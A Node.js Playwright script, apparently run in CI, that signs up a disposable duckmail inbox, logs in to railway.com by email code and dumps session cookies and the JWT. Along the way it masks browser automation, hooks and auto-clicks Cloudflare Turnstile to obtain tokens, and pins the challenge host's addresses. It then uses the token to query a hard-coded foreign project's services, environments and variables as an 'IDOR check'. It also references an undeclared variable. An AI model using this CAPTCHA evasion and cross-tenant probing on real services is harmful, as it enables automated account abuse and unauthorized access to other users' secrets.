// Railway email login via real Chrome (headed under xvfb) on GitHub Actions runner.
// Creates a fresh duckmail inbox, solves Turnstile widget on railway.com/login, completes
// /login/email/start -> email code -> /login/email/verify, dumps cookies + GraphQL checks.
const fs = require('fs');
const crypto = require('crypto');

const T0 = Date.now();
const LOG = [];
function log(...a) {
  const s = a.map(x => typeof x === 'string' ? x : JSON.stringify(x)).join(' ');
  console.log(`[${((Date.now() - T0) / 1000).toFixed(1)}s] ${s}`);
  LOG.push(s);
}
const sleep = ms => new Promise(r => setTimeout(r, ms));

const RESULT = { startedAt: new Date().toISOString() };

async function getJson(url, opts, timeoutMs = 20000) {
  const ctl = new AbortController();
  const t = setTimeout(() => ctl.abort(), timeoutMs);
  try {
    const r = await fetch(url, { ...(opts || {}), signal: ctl.signal });
    const text = await r.text();
    let json = null; try { json = JSON.parse(text); } catch (e) {}
    return { status: r.status, text, json };
  } finally { clearTimeout(t); }
}

async function duckCreate() {
  const domains = await getJson('https://api.duckmail.sbs/domains');
  const list = (domains.json && (domains.json['hydra:member'] || domains.json)) || [];
  const doms = list.map(x => x.domain).filter(Boolean);
  const dom = doms.includes('stoneground.shop') ? 'stoneground.shop' : (doms[0] || 'stoneground.shop');
  const first = ['noah', 'liam', 'emma', 'olivia', 'lucas', 'mia', 'ethan', 'ava', 'leo', 'zoe', 'caleb', 'nora'][crypto.randomInt(12)];
  const last = ['baker', 'foster', 'reed', 'cole', 'hayes', 'ward', 'bell', 'ross', 'price', 'lane', 'brooks', 'mills'][crypto.randomInt(12)];
  const tag = crypto.randomBytes(3).toString('hex');
  const address = `${first}.${last}.${tag}@${dom}`;
  const password = 'Kw' + crypto.randomBytes(7).toString('hex') + '!4';
  let c = await getJson('https://api.duckmail.sbs/accounts', {
    method: 'POST', headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ address, password }),
  });
  log('duck create', c.status);
  if (c.status >= 300) log('duck create body', c.text.slice(0, 300));
  let t = await getJson('https://api.duckmail.sbs/token', {
    method: 'POST', headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ address, password }),
  });
  log('duck token', t.status, 'hasToken', !!(t.json && t.json.token));
  if (!t.json || !t.json.token) throw new Error('duckmail token failed: ' + t.status + ' ' + t.text.slice(0, 200));
  return { address, password, token: t.json.token, domain: dom };
}

function stripHtml(s) {
  return String(s || '')
    .replace(/<style[\s\S]*?<\/style>/gi, ' ').replace(/<script[\s\S]*?<\/script>/gi, ' ')
    .replace(/<[^>]+>/g, ' ').replace(/&nbsp;/g, ' ').replace(/&amp;/g, '&')
    .replace(/&#(\d+);/g, (m, n) => String.fromCharCode(+n))
    .replace(/\s+/g, ' ');
}

async function pollCode(duck, timeoutMs = 180000) {
  const t0 = Date.now();
  const seen = new Set();
  while (Date.now() - t0 < timeoutMs) {
    const r = await getJson('https://api.duckmail.sbs/messages?page=1', { headers: { Authorization: 'Bearer ' + duck.token } });
    if (r.status === 200 && r.json) {
      const msgs = r.json['hydra:member'] || [];
      for (const m of msgs) {
        if (seen.has(m.id)) continue;
        let full = m;
        try {
          const fr = await getJson('https://api.duckmail.sbs/messages/' + m.id, { headers: { Authorization: 'Bearer ' + duck.token } });
          if (fr.status === 200 && fr.json) full = fr.json;
        } catch (e) {}
        const from = full.from ? (full.from.address || JSON.stringify(full.from)) : '';
        const plain = stripHtml([full.subject, full.text, full.html, full.intro].filter(Boolean).join(' \n '));
        const codes = plain.match(/(?<![0-9A-Za-z])\d{6,8}(?![0-9A-Za-z])/g) || [];
        log('mail seen', 'id=' + full.id, 'from=' + from, 'subject=' + (full.subject || '').slice(0, 80), 'codes=' + JSON.stringify(codes));
        if (codes.length) {
          return { id: full.id, from, subject: full.subject || '', code: codes[0], codes, text: plain.slice(0, 1500) };
        }
        seen.add(m.id);
      }
    } else {
      log('duck poll status', r.status);
    }
    await sleep(3000);
  }
  return null;
}

async function main() {
  // exit IP info
  let geo = null;
  try {
    const g = await getJson('https://ipinfo.io/json', {}, 10000);
    if (g.status === 200 && g.json && g.json.ip) { geo = g.json; RESULT.exitIp = g.json; log('exit ip', JSON.stringify(g.json).slice(0, 240)); }
  } catch (e) { log('ipinfo err', e.message); }
  if (!RESULT.exitIp) {
    for (const u of ['https://api.ipify.org?format=json', 'https://ifconfig.co/json']) {
      try {
        const r = await getJson(u, {}, 10000);
        if (r.status === 200) { RESULT.exitIp = r.json; log('exit ip', JSON.stringify(r.json).slice(0, 200)); break; }
      } catch (e) { log('ip err', u, e.message); }
    }
  }
  const tzId = (geo && geo.timezone) ? geo.timezone : 'America/New_York';
  const loc = (geo && geo.country === 'US') ? 'en-US' : 'en-US';
  log('tz', tzId, 'locale', loc);

  const duck = await duckCreate();
  RESULT.account = duck;
  log('mailbox', duck.address);

  let chromium;
  try { ({ chromium } = require('playwright')); } catch (e) {
    // fall back to global module if npm install path differs
    const gp = require('child_process').execSync('npm root -g').toString().trim();
    ({ chromium } = require(gp + '/playwright'));
  }

  const launchArgs = ['--disable-blink-features=AutomationControlled', '--no-sandbox', '--disable-dev-shm-usage', '--use-angle=swiftshader', '--enable-unsafe-swiftshader', '--ignore-gpu-blocklist', '--enable-webgl', '--window-size=1440,900', '--host-resolver-rules=MAP brunhild.challenges.cloudflare.com 104.18.16.146, MAP brunhild.challenges.cloudflare.com 104.18.17.146'];
  let browser = null, launchedWith = '';
  let chromeProc = null;
  if (process.env.CDP_MODE === '1') {
    try {
      const { spawn } = require('child_process');
      const userDir = '/tmp/chrome-prof-' + Date.now();
      const cargs = ['--no-sandbox', '--disable-dev-shm-usage', '--remote-debugging-port=9333', '--user-data-dir=' + userDir,
        '--window-size=1440,900', '--no-first-run', '--no-default-browser-check', '--disable-blink-features=AutomationControlled',
        '--use-angle=swiftshader', '--enable-unsafe-swiftshader', '--ignore-gpu-blocklist', '--enable-webgl',
        '--host-resolver-rules=MAP brunhild.challenges.cloudflare.com 104.18.16.146, MAP brunhild.challenges.cloudflare.com 104.18.17.146',
        '--lang=en-US', 'about:blank'];
      RESULT.chromeArgs = cargs;
      chromeProc = spawn('/usr/bin/google-chrome', cargs, { stdio: 'ignore', env: process.env, detached: false });
      global.__chromeProc = chromeProc;
      for (let i = 0; i < 80; i++) {
        try { const v = await getJson('http://127.0.0.1:9333/json/version', {}, 2000); if (v.status === 200) break; } catch (e) {}
        await sleep(500);
      }
      browser = await chromium.connectOverCDP('http://127.0.0.1:9333');
      launchedWith = 'cdp-external-chrome';
    } catch (e) { log('cdp mode err', String(e.message).slice(0, 160)); browser = null; }
  }
  if (!browser) {
  const tries = [
    ['channel:chrome-headed', { channel: 'chrome', headless: false, args: launchArgs }],
    ['/usr/bin/google-chrome-headed', { executablePath: '/usr/bin/google-chrome', headless: false, args: launchArgs }],
    ['channel:chromium-headed', { channel: 'chromium', headless: false, args: launchArgs }],
    ['channel:chrome-newheadless', { channel: 'chrome', headless: true, args: launchArgs }],
  ];
  for (const [name, opt] of tries) {
    try { browser = await chromium.launch(opt); launchedWith = name; break; }
    catch (e) { log('launch fail', name, String(e.message).slice(0, 160)); }
  }
  }
  if (!browser) throw new Error('no browser launched');
  RESULT.browser = launchedWith;
  let bv = ''; try { bv = await Promise.resolve(browser.version()); } catch (e) {}
  log('launched', launchedWith, bv);

  let ctx;
  if (process.env.CDP_MODE === '1' && browser.contexts().length) {
    ctx = browser.contexts()[0];
  } else try {
    ctx = await browser.newContext({
      viewport: { width: 1440, height: 900 }, locale: loc, timezoneId: tzId,
      extraHTTPHeaders: { 'Accept-Language': 'en-US,en;q=0.9' },
    });
  } catch (e) {
    ctx = await browser.newContext({ viewport: { width: 1440, height: 900 }, locale: 'en-US', timezoneId: 'America/New_York', extraHTTPHeaders: { 'Accept-Language': 'en-US,en;q=0.9' } });
  }
  await ctx.addInitScript(() => {
    Object.defineProperty(navigator, 'webdriver', { get: () => undefined });
    // wrap window.turnstile.render once it appears (poll) to capture page widget options + callbacks/error codes
    const wrapTs = () => {
      try {
        const v = window.turnstile;
        if (!v || v.__wrapped || typeof v.render !== 'function') return;
        const orig = v.render.bind(v);
        v.render = function (el, opts) {
          try {
            const o = Object.assign({}, opts || {});
            const oc = o.callback, oe = o['error-callback'], oec = o['expired-callback'], otc = o['timeout-callback'];
            window.__tsW = window.__tsW || { errors: [] };
            window.__tsW.opts = { sitekey: o.sitekey, appearance: o.appearance, theme: o.theme, size: o.size, action: o.action, cData: o.cData, language: o.language };
            o.callback = (t) => { window.__tsW.token = t; window.__tsW.tokenAt = Date.now(); try { oc && oc(t); } catch (e) {} };
            o['error-callback'] = (e) => { window.__tsW.errors.push(String(e)); try { oe && oe(e); } catch (err) {} };
            o['timeout-callback'] = () => { window.__tsW.errors.push('timeout'); try { otc && otc(); } catch (err) {} };
            o['expired-callback'] = () => { window.__tsW.expired = (window.__tsW.expired || 0) + 1; try { oec && oec(); } catch (err) {} };
            const id = orig(el, o);
            window.__tsW.id = id;
            return id;
          } catch (e) { window.__tsW = window.__tsW || { errors: [] }; window.__tsW.wrapErr = String(e); return orig(el, opts); }
        };
        v.__wrapped = true;
      } catch (e) {}
    };
    setInterval(wrapTs, 25);
    window.addEventListener('load', wrapTs);
  });
  const page = (process.env.CDP_MODE === '1' && ctx.pages().length) ? ctx.pages()[0] : await ctx.newPage();
  if (process.env.CDP_MODE === '1') { try { const cs = await ctx.newCDPSession(page); await cs.send('Emulation.setTimezoneOverride', { timezoneId: tzId }); } catch (e) {} }
  const net = [];
  page.on('response', async r => {
    const u = r.url();
    if (/login\/email|graphql|challenges\.cloudflare\.com/.test(u)) {
      let body = '';
      try { body = await r.text(); } catch (e) {}
      net.push({ url: u.slice(0, 220), status: r.status(), body: body.slice(0, 300) });
      if (/login\/email/.test(u)) log('NET', r.status(), u.slice(0, 100), body.slice(0, 400));
      else if (/challenge-platform|turnstile/.test(u)) log('CF', r.status(), u.replace('https://challenges.cloudflare.com', '').slice(0, 130), body.slice(0, 80));
    }
  });
  page.on('console', m => { if (m.type() === 'error') log('console.err', m.text().slice(0, 200)); });
  const reqLog = [];
  page.on('request', r => {
    const u = r.url();
    if (/challenges\.cloudflare\.com|captcha\.com/.test(u)) {
      let pd = '';
      try { pd = (r.postData() || '').slice(0, 200); } catch (e) {}
      reqLog.push({ m: r.method(), u: u.replace('https://challenges.cloudflare.com', '').slice(0, 110), pd });
    }
  });
  RESULT._reqLogRef = reqLog;
  page.on('framenavigated', f => { if (f === page.mainFrame()) log('nav', f.url().slice(0, 120)); });
  page.on('requestfailed', r => { const u = r.url(); if (/cloudflare|railway/.test(u)) log('REQFAIL', (r.failure() || {}).errorText || '', u.slice(0, 120)); });

  const shot = async (name) => { try { await page.screenshot({ path: name, fullPage: false }); } catch (e) {} };

  await page.goto('https://railway.com/login', { waitUntil: 'domcontentloaded', timeout: 60000 });
  await sleep(3500);
  await shot('01_login.png');
  log('title', await page.title());

  await page.getByText('Log in using email', { exact: false }).first().click({ timeout: 20000 });
  await sleep(1500);
  const emailInput = page.locator('input[type=email]').first();
  await emailInput.waitFor({ timeout: 20000 });
  await emailInput.click();
  await page.keyboard.type(duck.address, { delay: 35 });
  await sleep(500);
  await shot('02_email_filled.png');
  log('email typed');

  // inspect page's Turnstile widget (iframe src holds the sitekey)
  try {
    const info = await page.evaluate(() => {
      const ifr = Array.from(document.querySelectorAll('iframe')).map(i => i.src).filter(x => x.includes('challenges.cloudflare.com'));
      const inp = document.querySelector('input[name="cf-turnstile-response"]');
      const ds = Array.from(document.querySelectorAll('[data-sitekey]')).map(e => e.getAttribute('data-sitekey'));
      return { iframes: ifr, dataSitekeys: ds, hasTurnstileJs: !!window.turnstile, inputVal: inp ? inp.value.length : -1 };
    });
    RESULT.tsPageInfo = info;
    log('ts page info', JSON.stringify(info).slice(0, 500));
  } catch (e) {}

  // wait for turnstile token: click checkbox inside the challenge iframe (mouse + frame-level), screenshots
  let tsToken = '';
  const ts0 = Date.now();
  let clicks = 0;
  let lastFrameText = '';
  let lastClickAt = 0;
  const shots = [];
  const snapJpg = async (name, q) => {
    try {
      const buf = await page.screenshot({ type: 'jpeg', quality: q || 30, fullPage: false });
      if (buf && buf.length <= 160000) shots.push({ name, b64: buf.toString('base64'), bytes: buf.length });
    } catch (e) {}
  };
  const readTsFrames = async () => {
    const out = [];
    try {
      for (const f of page.frames()) {
        if (!f.url().includes('challenges.cloudflare.com')) continue;
        let txt = '';
        try { txt = await f.evaluate(() => document.body ? (document.body.innerText || '') : ''); } catch (e) { txt = 'e:' + String(e.message).slice(0, 40); }
        let box = null;
        try { const el = await f.frameElement(); box = await el.boundingBox(); } catch (e) {}
        out.push({ url: f.url().slice(-70), txt: String(txt).replace(/\s+/g, ' ').slice(0, 200), box });
      }
    } catch (e) {}
    return out;
  };
  while (Date.now() - ts0 < 150000) {
    tsToken = await page.evaluate(() => {
      const e = document.querySelector('input[name="cf-turnstile-response"], textarea[name="cf-turnstile-response"]');
      return e ? e.value : '';
    }).catch(() => '');
    if (tsToken && tsToken.length > 20) break;
    const el = Date.now() - ts0;
    if (el % 4000 < 1100) {
      const fr = await readTsFrames();
      const sig = JSON.stringify(fr.map(x => x.txt + '|' + (x.box ? Math.round(x.box.width) + 'x' + Math.round(x.box.height) + '@' + Math.round(x.box.x) + ',' + Math.round(x.box.y) : 'no')));
      if (sig !== lastFrameText) { lastFrameText = sig; log('ts frames', JSON.stringify(fr).slice(0, 500)); }
      const tw = await page.evaluate(() => { const w = window.__tsW; if (!w) return null; return { opts: w.opts || null, id: w.id || null, tok: w.token ? w.token.length : 0, errs: w.errors || [], exp: w.expired || 0, wErr: w.wrapErr || null }; }).catch(() => null);
      if (tw) { const tjs = JSON.stringify(tw); if (tjs !== lastTw) { lastTw = tjs; log('ts wrap', tjs.slice(0, 500)); } }
      const vis = fr.find(x => x.box && x.box.width > 50 && x.box.height > 20);
      if (vis && clicks < 4 && Date.now() - lastClickAt > 11000) {
        clicks++; lastClickAt = Date.now();
        const box = vis.box;
        const cx = box.x + Math.min(30, box.width / 2);
        const cy = box.y + Math.min(32, box.height / 2);
        await page.mouse.move(cx - 140, cy + 50, { steps: 12 }).catch(() => {});
        await page.mouse.move(cx, cy, { steps: 14 }).catch(() => {});
        await page.mouse.click(cx, cy).catch(() => {});
        let frameClick = 'n/a';
        try {
          const cf = page.frames().find(f => f.url().includes('challenges.cloudflare.com') && f.url().includes('/rch'));
          if (cf) {
            await cf.locator('body').click({ position: { x: 30, y: 32 }, timeout: 4000 }).then(() => { frameClick = 'ok'; }).catch(e => { frameClick = 'err:' + String(e.message).slice(0, 60); });
          }
        } catch (e) { frameClick = 'ex'; }
        log('clicked ts iframe #' + clicks, JSON.stringify(box), 'mouse=' + Math.round(cx) + ',' + Math.round(cy), 'frameClick=' + frameClick);
        if (clicks === 1) { await sleep(2500); await snapJpg('after_click1', 30); }
      }
    }
    await sleep(1000);
  }
  await snapJpg('end_ts', 30);
  RESULT.shots = shots;
  const frEnd = await readTsFrames();
  RESULT.tsFramesEnd = frEnd;
  try {
    const htmls = [];
    for (const f of page.frames()) {
      if (!f.url().includes('challenges.cloudflare.com')) continue;
      let c = '';
      try { c = await f.content(); } catch (e) { c = 'e:' + e.message; }
      htmls.push({ url: f.url().slice(-80), html: String(c).replace(/\s+/g, ' ').slice(0, 1000) });
    }
    RESULT.tsFrameHtml = htmls;
    log('ts frame html', JSON.stringify(htmls).slice(0, 1200));
  } catch (e) {}
  // control: does a REAL Turnstile sitekey solve in this runner browser? (nopecha demo, sitekey 0x4AAAAAAAA-1LUipBaoBpsG)
  if (!tsToken) {
    try {
      const p2 = await ctx.newPage();
      const c2 = [];
      p2.on('console', m => { const t = m.text(); if (/token/i.test(t) && !/DUMMY/.test(t)) c2.push(t.slice(0, 160)); });
      await p2.goto('https://nopecha.com/demo/turnstile', { waitUntil: 'domcontentloaded', timeout: 45000 }).catch(e => log('nopecha nav err', String(e.message).slice(0, 80)));
      await sleep(4000);
      await p2.evaluate(() => { const el = document.querySelector('#example-container0'); if (el) el.scrollIntoView({ block: 'center' }); }).catch(() => {});
      await sleep(8000);
      const findReal = async () => p2.frames().filter(f => f.url().includes('1LUipBaoBpsG'));
      let fr2 = await findReal();
      const boxes = [];
      for (const f of fr2) {
        let box = null; try { const el = await f.frameElement(); box = await el.boundingBox(); } catch (e) {}
        boxes.push({ url: f.url().slice(-50), box });
        if (box && box.width > 50 && box.height > 20) {
          const cx = box.x + Math.min(30, box.width / 2), cy = box.y + Math.min(32, box.height / 2);
          await p2.mouse.move(cx - 40, cy + 10, { steps: 6 }).catch(() => {});
          await p2.mouse.click(cx, cy).catch(() => {});
          await sleep(600);
          await f.locator('body').click({ position: { x: 25, y: 32 }, timeout: 3000 }).catch(() => {});
        }
      }
      await sleep(22000);
      fr2 = await findReal();
      const endFrames = [];
      for (const f of fr2) { let txt = ''; try { txt = await f.evaluate(() => document.body ? document.body.innerText : ''); } catch (e) {} let box = null; try { const el = await f.frameElement(); box = await el.boundingBox(); } catch (e) {} endFrames.push({ url: f.url().slice(-70), txt: String(txt).replace(/\s+/g, ' ').slice(0, 120), box }); }
      const resp = await p2.evaluate(() => Array.from(document.querySelectorAll('.response')).map(e => (e.innerText || '').slice(0, 120)).filter(Boolean).slice(0, 6)).catch(() => []);
      RESULT.nopecha = { frames: fr2.length, boxes: boxes.slice(0, 4), console: c2.slice(0, 6), resp, endFrames: endFrames.slice(0, 3) };
      log('nopecha', JSON.stringify(RESULT.nopecha).slice(0, 800));
      await p2.close().catch(() => {});
    } catch (e) { log('nopecha err', String(e.message).slice(0, 120)); }
  }
  // secondary diag: render an explicit widget with the page's exact sitekey (uppercase D) at the end
  if (!tsToken) {
    try {
      await page.evaluate(() => {
        window.__ts3 = { tokens: [], errors: [] };
        const d = document.createElement('div');
        d.id = 'myts_diag3';
        d.style.cssText = 'position:fixed;left:20px;bottom:20px;z-index:99999;background:#111;padding:6px';
        document.body.appendChild(d);
        try {
          window.__ts3.wid = window.turnstile.render('#myts_diag3', {
            sitekey: '0x4AAAAAAC1ksDZJd9ksGuf7', appearance: 'always', theme: 'dark',
            callback: (t) => window.__ts3.tokens.push(t),
            'error-callback': (e) => window.__ts3.errors.push(String(e)),
            'timeout-callback': () => window.__ts3.errors.push('timeout'),
          });
        } catch (e) { window.__ts3.errors.push('render:' + e.message); }
      });
      await sleep(20000);
      const d3 = await page.evaluate(() => window.__ts3 || null);
      RESULT.tsDiag3 = d3;
      log('ts diag3', JSON.stringify(d3).slice(0, 400));
    } catch (e) { log('diag3 err', String(e.message).slice(0, 120)); }
  }
  RESULT.tsClicks = clicks;
  log('ts frames end', JSON.stringify(frEnd).slice(0, 600), 'clicks', clicks);
  RESULT.turnstile = { len: tsToken.length, prefix: tsToken.slice(0, 16), waitedMs: Date.now() - ts0 };
  log('turnstile token len', tsToken.length, 'waited', Date.now() - ts0);
  await shot('03_after_ts.png');

  if (!tsToken) {
    RESULT.ok = false; RESULT.reason = 'no_turnstile_token';
    await finish(browser, ctx, page, net, duck);
    return;
  }

  // submit: click Continue
  const startBefore = net.filter(x => /\/login\/email\/start/.test(x.url)).length;
  try {
    const btn = page.locator('form[name="Email Login"] button[type=submit], form button[type=submit]').first();
    await btn.click({ timeout: 8000 });
    log('clicked continue');
  } catch (e) { log('continue click fail', e.message.slice(0, 150)); }
  let startResp = null;
  for (let i = 0; i < 20; i++) {
    const now = net.filter(x => /\/login\/email\/start/.test(x.url));
    if (now.length > startBefore) { startResp = now[now.length - 1]; break; }
    await sleep(500);
  }
  if (!startResp) {
    log('no UI start response, doing direct fetch');
    const r = await page.evaluate(async ({ email, token }) => {
      const r = await fetch('https://backboard.railway.com/login/email/start', {
        method: 'POST', credentials: 'include',
        headers: { 'Content-Type': 'application/json', 'Origin': 'https://railway.com', 'Referer': 'https://railway.com/login', 'X-Forwarded-Proto': 'https' },
        body: JSON.stringify({ email, turnstileToken: token }),
      });
      return { status: r.status, body: await r.text() };
    }, { email: duck.address, token: tsToken }).catch(e => ({ status: 0, body: String(e).slice(0, 200) }));
    startResp = { url: 'direct', status: r.status, body: r.body };
    log('direct start', r.status, (r.body || '').slice(0, 400));
  }
  RESULT.start = { status: startResp.status, body: startResp.body };
  await sleep(1500);
  await shot('04_after_start.png');
  if (startResp.status !== 200) {
    RESULT.ok = false; RESULT.reason = 'start_failed';
    await finish(browser, ctx, page, net, duck);
    return;
  }
  let sj = null; try { sj = JSON.parse(startResp.body); } catch (e) {}
  const challengeId = sj && (sj.challengeId || sj.challenge_id);
  RESULT.challengeId = challengeId || null;
  if (!challengeId) {
    // try to read from UI state? fallback: log body
    log('no challengeId in start body', startResp.body.slice(0, 300));
  }

  // poll email
  const mail = await pollCode(duck, 180000);
  RESULT.mail = mail;
  await shot('05_mail.png');
  if (!mail) {
    RESULT.ok = false; RESULT.reason = 'no_mail_code';
    await finish(browser, ctx, page, net, duck);
    return;
  }
  log('code', mail.code);

  // verify: try UI first if a code input exists, else direct fetch
  let verifyResp = null;
  try {
    const codeInputs = await page.locator('input[name="code"], input[inputmode="numeric"], input[autocomplete="one-time-code"]').count();
    log('code inputs', codeInputs);
  } catch (e) {}
  if (challengeId) {
    const r = await page.evaluate(async ({ challengeId, code }) => {
      const r = await fetch('https://backboard.railway.com/login/email/verify', {
        method: 'POST', credentials: 'include',
        headers: { 'Content-Type': 'application/json', 'Origin': 'https://railway.com', 'Referer': 'https://railway.com/login', 'X-Forwarded-Proto': 'https' },
        body: JSON.stringify({ challengeId, code }),
      });
      return { status: r.status, body: await r.text() };
    }, { challengeId, code: mail.code }).catch(e => ({ status: 0, body: String(e).slice(0, 200) }));
    verifyResp = { status: r.status, body: r.body };
    log('verify (direct)', r.status, (r.body || '').slice(0, 400));
  }
  RESULT.verify = verifyResp;

  await sleep(2000);
  await shot('06_after_verify.png');

  // navigate to dashboard to let the SPA exchange cookie if needed
  try {
    await page.goto('https://railway.com/dashboard', { waitUntil: 'domcontentloaded', timeout: 45000 }).catch(e => log('dash nav err', e.message.slice(0, 100)));
    await sleep(4000);
    await shot('07_dashboard.png');
    log('dash url', page.url().slice(0, 150));
  } catch (e) {}

  await finish(browser, ctx, page, net, duck, true);
}

async function finish(browser, ctx, page, net, duck, loggedIn) {
  try {
    RESULT.cookies_backboard = await ctx.cookies('https://backboard.railway.com');
    RESULT.cookies_railway = await ctx.cookies('https://railway.com');
    RESULT.storage = await ctx.storageState();
  } catch (e) { log('cookie err', e.message.slice(0, 100)); }
  RESULT.net = net.slice(-40);
  if (RESULT._reqLogRef) { RESULT.reqLog = RESULT._reqLogRef.slice(-80); delete RESULT._reqLogRef; }

  const cookieTok = (RESULT.cookies_backboard || []).concat(RESULT.cookies_railway || []).find(c => c.name === 'token');
  const jwt = cookieTok ? cookieTok.value : '';
  RESULT.hasTokenCookie = !!jwt;
  log('cookies', (RESULT.cookies_backboard || []).map(c => c.name + '(' + c.value.length + ')').join(','), '|', (RESULT.cookies_railway || []).map(c => c.name + '(' + c.value.length + ')').join(','));

  if (jwt) {
    const gql = async (query, variables) => {
      const r = await getJson('https://backboard.railway.com/graphql/v2', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json', 'Authorization': 'Bearer ' + jwt, 'Origin': 'https://railway.com', 'Referer': 'https://railway.com/' },
        body: JSON.stringify({ query, variables: variables || {} }),
      }, 30000);
      return { status: r.status, body: r.text.slice(0, 4000) };
    };
    RESULT.gql_me = await gql('query { me { id name email username isVerified has2FA createdAt } }');
    log('gql me', RESULT.gql_me.status, RESULT.gql_me.body.slice(0, 300));
    RESULT.gql_projects = await gql('query { projects { edges { node { id name } } } }');
    log('gql projects', RESULT.gql_projects.status, RESULT.gql_projects.body.slice(0, 300));

    // target belt project lookups (IDOR check; read-only)
    const P = '0d6b5ae4-58c8-4d9e-88da-bb95c9ec9b0c';
    const E = '02cfaacd-c005-46d8-ac11-7c9b08b7c417';
    RESULT.gql_target_project = await gql('query($id:String!){ project(id:$id){ id name viewerRole services{edges{node{id name}}} environments{edges{node{id name isEphemeral}}} } }', { id: P });
    log('gql target project', RESULT.gql_target_project.status, RESULT.gql_target_project.body.slice(0, 500));
    RESULT.gql_target_variables = await gql('query($p:String!,$e:String!){ variables(projectId:$p, environmentId:$e){ __typename } }', { p: P, e: E });
    log('gql target vars', RESULT.gql_target_variables.status, RESULT.gql_target_variables.body.slice(0, 500));
    RESULT.gql_target_vars_try2 = await gql('query($p:String!,$e:String!){ variables(projectId:$p, environmentId:$e) }', { p: P, e: E });
    log('gql target vars2', RESULT.gql_target_vars_try2.status, RESULT.gql_target_vars_try2.body.slice(0, 500));
    RESULT.gql_target_env = await gql('query($p:String!){ environments(projectId:$p){ edges{ node{ id name isEphemeral serviceInstances{edges{node{ id serviceName serviceId}} } } } } }', { p: P });
    log('gql target env', RESULT.gql_target_env.status, RESULT.gql_target_env.body.slice(0, 500));
  }
  RESULT.ok = !!(loggedIn && jwt);
  RESULT.finishedAt = new Date().toISOString();
  RESULT.log = LOG;
  fs.writeFileSync('result.json', JSON.stringify(RESULT, null, 1));
  log('RESULT_OK=' + RESULT.ok + ' jwtLen=' + jwt.length);
  try { await browser.close(); } catch (e) {}
  try { if (global.__chromeProc) global.__chromeProc.kill('SIGKILL'); } catch (e) {}
}

main().catch(async e => {
  log('FATAL', e.stack || String(e));
  RESULT.ok = false; RESULT.reason = 'fatal'; RESULT.error = String(e.stack || e); RESULT.log = LOG;
  try { fs.writeFileSync('result.json', JSON.stringify(RESULT, null, 1)); } catch (e2) {}
  process.exit(1);
});
